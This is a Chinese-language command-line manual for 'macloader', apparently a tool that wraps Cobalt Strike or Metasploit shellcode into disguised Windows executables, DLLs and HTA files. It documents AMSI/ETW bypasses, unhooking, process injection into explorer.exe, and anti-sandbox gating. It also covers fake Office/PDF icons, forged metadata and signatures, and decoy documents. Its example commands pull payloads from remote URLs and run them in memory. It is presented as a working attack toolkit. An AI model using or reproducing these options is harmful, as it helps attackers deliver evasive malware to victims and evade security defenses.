# 命令行参考

所有 GUI 能力都能用 `--cli` 无界面模式驱动。程序内 `macloader --help` 与本文一致，
本文额外标注**取值域、默认值与组合注意**。

```bash
macloader --cli --payload <文件> [选项]
```

> 相对路径按**当前工作目录**解析；`--out-dir` 不存在会自动创建。

---

## 1. 通用

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--cli` | — | — | 进入无界面模式；只给 `--modules` / `--history` / `--config` 这类 CLI 专属参数时也会自动进 CLI，不必显式带 |
| `--help` | — | — | 打印用法（未知参数时也会打印） |
| `--version` | — | — | 打印 `macloader <版本>` |
| `--out-dir <目录>` | 路径 | `.` | 产物输出目录 |
| `--name <名>` | 文件名 | `loader.exe` | 输出文件名 |
| `--batch <json>` | 文件路径 | — | 批量生成，见 [§8](#8-批量) |

---

## 2. 载荷与构建

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--payload <文件>` | `.bin` `.raw` `.c` `.txt` | — | shellcode / 源码；`msf:` `donut:` 前缀触发转换；base64 与十六进制自动识别 |
| `--arch x64\|x86` | — | `x64` | 目标架构。**x86 不能配 `--harden`**（全部免杀项依赖 x64 直接系统调用，会校验报错而非静默忽略） |
| `--encoding <形态>` | `auto` `uuid` `b64` `b32` `chunk` `chunk_r` `raw` | `chunk` | 载荷在 C 源码里的形态；CS 实测：`chunk`/`uuid`/`b64`/`b32`/`chunk_r` 上线成功，`raw` 失败 |
| `--mode <方式>` | `direct` `fiber` `callback` `auto` | `direct` | 执行方式；CS 实测：`direct`/`fiber` 成功，`callback` 失败 |
| `--protect <保护>` | `rx` `rwx` `auto` | `rx` | 内存保护；CS 实测：`rx` 成功，`auto` 失败；`rwx` 谨慎 |
| `--load <方式>` | `embed` `remote` `local` | `embed` | 本地内嵌 / 远程拉取 / 分离加载（exe 与加密载荷分离）；远程需配 `--url`，local 需配 `--local-path` |
| `--url <URL>` | URL | — | 远程载荷地址；`\|` 分隔多个，每 URL 重试 2 次；WinHTTP 下载、不落盘 |
| `--local-path <路径>` | 相对路径 | — | 分离加载：外置加密载荷相对 exe 的路径；构建时自动产出同名 `.payload` 到 `--out-dir` |
| `--key <密钥>` | `0x41` 或十进制 | 随机 | 指定 XOR 密钥 |
| `--emit exe\|dll\|hta` | — | `exe` | 输出形态；`dll` 导出 `Run`/`Load` 并由 `DllMain` 自动执行，`hta` 走 PowerShell 反射加载 |
| `--cipher xor\|chacha20` | — | `xor` | 载荷加密算法（ChaCha20 有 RFC 7539 向量测试） |
| `--inject none\|remote\|apc\|earlybird\|section` | — | `none` | 注入方式；`section` 为 x64 映射注入（不调 `WriteProcessMemory`，payload 以 `PAGE_EXECUTE_READ` 落地），仅 `arch=x64` |
| `--inject-target <名>` | 进程名 | `explorer.exe` | 注入目标进程 |

### 免杀增强

| 参数 | 取值 | 说明 |
|---|---|---|
| `--harden <项>` | `unhook` `etw` `etwti` `amsi` `indirect` `diskssn` `stomp` `amsi_hwbp` `etw_hwbp` `antiext`（逗号分隔，共 10 项） | 运行时与遥测压制；可多项叠加。`amsi_hwbp`/`etw_hwbp` 用 DR0/DR1 硬件断点，只对当前线程生效（注入/回调路径下不生效）；`antiext` 是用户名/磁盘/时钟/注册表/鼠标五项反沙箱扩展，误杀率偏高 |
| `--stomp-dll <名>` | DLL 名 | 模块踩踏目标，默认 `winhttp.dll` |
| `--anti-strict` | — | 旧开关，等价于 `--anti-action exit`（向后兼容） |
| `--anti-action <动作>` | `off` `exit` `weighted` `delay-exit` | `off` | 反分析动作；`weighted` 按 7 类检测项加权打分，累计达阈值才退出（降低误杀）；`delay-exit` 达标后延迟 5s 再退，打断时序关联 |
| `--anti-threshold <0-100>` | 整数 | `60` | `weighted` / `delay-exit` 的退出阈值 |
| `--guard <规则>` | 见下 | — | **投放门禁**：产物运行时判定，支持 `;` 分隔多条规则；相对路径按 exe 所在目录解析；在任何下载/解密动作之前执行 |
| `--guard-mode require\|forbid` | `require` / `forbid` | `require` | 无前缀规则的默认模式 |
| `--no-hmac` | — | 关闭载荷 HMAC-SHA256 完整性校验（不建议；外置载荷可被替换） |
| `--beacon-delay <ms>` | 整数 | `0` | 首连前延迟（仅 remote），建议 30000-180000；对抗短时沙箱采样 |

**`--guard` 规则语法**（`;` 分隔，最多 8 条）：

| 写法 | 含义 |
|---|---|
| `license.dat` | 文件必须存在才执行（require） |
| `sandbox.tag:forbid` | 文件存在则不执行（适合沙箱标记文件） |
| `sha256:app.dll:<64位hex>` | 文件 SHA-256 必须等于给定值（内容校验，防空文件绕过） |
| `minsize:notes.pdf:1024` | 文件大小下限（字节） |

示例：`--guard 'license.dat; sandbox.tag:forbid; sha256:config.bin:<hex>' --anti-action weighted --anti-threshold 70 --beacon-delay 60000`

### 资源与元数据

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--icon lib:<名>\|路径` | `lib:notepad` `lib:word` `lib:excel` `lib:ppt` `lib:pdf` `lib:pdf-2` `lib:pdf-3`，或 `.ico` / `.png` / `.jpg` | 无 | 图标库按名字推导证书主题（`preset_meta` / `resolve_subject`） |
| `--decoy <文件>` | PDF 路径 | — | 内嵌诱饵文档 |
| `--preset <名>` | `adobe` `office` `chrome` 等 | — | 资源元数据预设 |
| `--manifest <级别>` | `asInvoker` `requireAdministrator` | — | manifest 提权级别 |
| `--time <模式>` | `none` `custom` `random` | `random` | 时间戳伪造；默认按近两年随机取，和界面一致 |
| `--time-value <时间>` | `2024-03-01T10:30` | — | `--time custom` 时使用 |
| `--no-res` | — | — | 关闭完整资源伪装 |
| `--no-obf` | — | — | 关闭编译期代码随机化与字符串拆分 |
| `--no-errors` | — | — | 抑制错误弹窗 |
| `--no-junk` | — | — | `--no-obf` 的历史别名（旧版只关垃圾 TU，现在整体归 `obfuscate`） |
| `--console` | — | — | 保留控制台窗口 |

---

## 2.5 配置中心与诊断（v1.5+）

| 参数 | 取值 | 说明 |
|---|---|---|
| `--config` | — | 打印配置文件路径 + 生效摘要（加 `--json` 输出机器可读） |
| `--config-export <路径>` | 文件 | 导出当前配置到指定 TOML |
| `--config-import <路径>` | 文件 | 导入配置；默认整体替换 |
| `--config-merge` | — | 配合 `--config-import`：合并而非替换 |
| `--config-mode replace\|merge` | — | 显式指定导入模式（等价写法） |
| `--modules [id]` | 模块 id | 列出全部模块描述符；给 id 则看单项 |
| `--json` | — | 让 `--modules` / `--config` 输出 JSON |
| `--trace` | — | 构建时把阶段与耗时落盘为 JSONL（配置中心 `general.trace = true` 时默认开启） |

---

## 3. 签名

| 参数 | 取值 | 说明 |
|---|---|---|
| `--no-sign` | — | 跳过签名（默认会自签名） |
| `--pfx <p12>` | 证书路径 | 用外部证书替代自签名 |
| `--pfx-pass <口令>` | — | 配套口令 |
| `--sign` | — | 显式开启签名（默认已开；与 `--no-sign` 同时出现时以后者为准） |
| `--sign-alg sha1\|sha256` | — | 摘要算法 |
| `--tsa <URL>` | 时间戳服务器 | 支持多 TSA 重试，默认 `http://tsa.wotrus.com` |
| `--cert-subj <主题>` | — | 证书主题；缺省按图标推导，保证图标-版本信息-证书三者自洽 |

---

## 4. 动态验证

| 参数 | 取值 | 默认 | 说明 |
|---|---|---|---|
| `--verify <exe>` | — | — | 验证 loader 链路，**不引爆载荷** |
| `--verify-backend` | `wine` `native` `command` | `wine` | 三档后端 |
| `--verify-cmd <命令>` | 命令串 | — | `command` 后端使用；`{exe}` 会被替换为产物路径 |
| `--verify-timeout <ms>` | 整数 | `30000` | 超时毫秒数 |

协议：loader 走到执行前写 `LDR_VERIFY_MARKER` 并返回（`LDR_VERIFY_ONLY=1`），
外部据此判定「链路通」而非「载荷跑通」。

```bash
macloader --cli --verify out/loader.exe --verify-backend command \
  --verify-cmd 'smbclient ... -c "put {exe}" && echo VERIFY_OK'
```

---

## 5. 实验库

| 参数 | 说明 |
|---|---|
| `--history [n]` | 查看最近 n 条构建记录 |
| `--stats [facet]` | 按参数分组统计通过率（`encoding` / `mode` / `protect` / `harden` …） |
| `--attribution` | 归因：哪组参数组合稳定通过 |
| `--clear-history` | 清空实验库 |

build 与 verify 两条 JSONL 记录按产物 `sha256` 关联。
记录位置：`~/.macloader/`（Windows 为 `%APPDATA%\MacLoader`）。

---

## 6. 批量

`--batch jobs.json`，两种结构：

```json
[
  { "payload": "a.bin", "encoding": "chunk", "name": "a.exe" },
  { "payload": "b.bin", "mode": "fiber",   "name": "b.exe" }
]
```

```json
{
  "base":  { "encoding": "chunk", "arch": "x64", "out_dir": "out" },
  "items": [
    { "payload": "a.bin", "name": "a.exe" },
    { "payload": "b.bin", "name": "b.exe", "harden": ["etw", "amsi"] }
  ]
}
```

---


## 7. 环境变量

| 变量 | 作用 |
|---|---|
| `MACLOADER_SEED=<n>` | 固定随机序列，同配置产出逐字节相同（v1.3.0 起含 PE `CheckSum`） |
| `MACLOADER_KEEP=1` | 保留中间 C 源码目录，便于排查编译失败 |
| `MACLOADER_CONFIG_DIR=<目录>` | 重定向配置/方案/实验库根目录（多实例隔离用） |
| `LDR_VERIFY_ONLY=1` | 产物运行期：写完 marker 就返回，不执行载荷（`--verify` 依赖它） |
| `LDR_STRICT=1` | 产物运行期：强制「反分析命中即退出」，覆盖编译期 `--anti-action` |
| `LDR_DLL_MANUAL=1` | DLL 形态：不在 `DllMain` 里自动建线程，只由 `Run`/`Load` 触发 |

---

## 8. 组合速查

```bash
# 最稳的本地内嵌 exe
macloader --cli --payload p.bin --out-dir out --encoding chunk --protect rx --icon lib:pdf

# 远程拉取 + 早鸟注入 + ChaCha20 + 完整反沙箱链
macloader --cli --payload p.bin --url 'https://a.example/x|https://b.example/x' \
  --load remote --inject earlybird --cipher chacha20 --harden unhook,indirect,etw,amsi \
  --guard 'license.dat; sandbox.tag:forbid' --anti-action weighted --anti-threshold 70 \
  --beacon-delay 60000

# 分离加载：exe 与加密载荷分开投放（HMAC 防替换）
macloader --cli --payload p.bin --out-dir out --load local --local-path payload.bin \
  --cipher chacha20 --guard license.dat

# 内容校验门禁：防止随手建个同名空文件绕过
macloader --cli --payload p.bin --guard 'sha256:license.dat:<64位hex>'

# DLL 侧载
macloader --cli --payload p.bin --out-dir out --emit dll --cipher chacha20 --inject earlybird

# HTA（PowerShell 反射加载）
macloader --cli --payload p.bin --out-dir out --emit hta

```
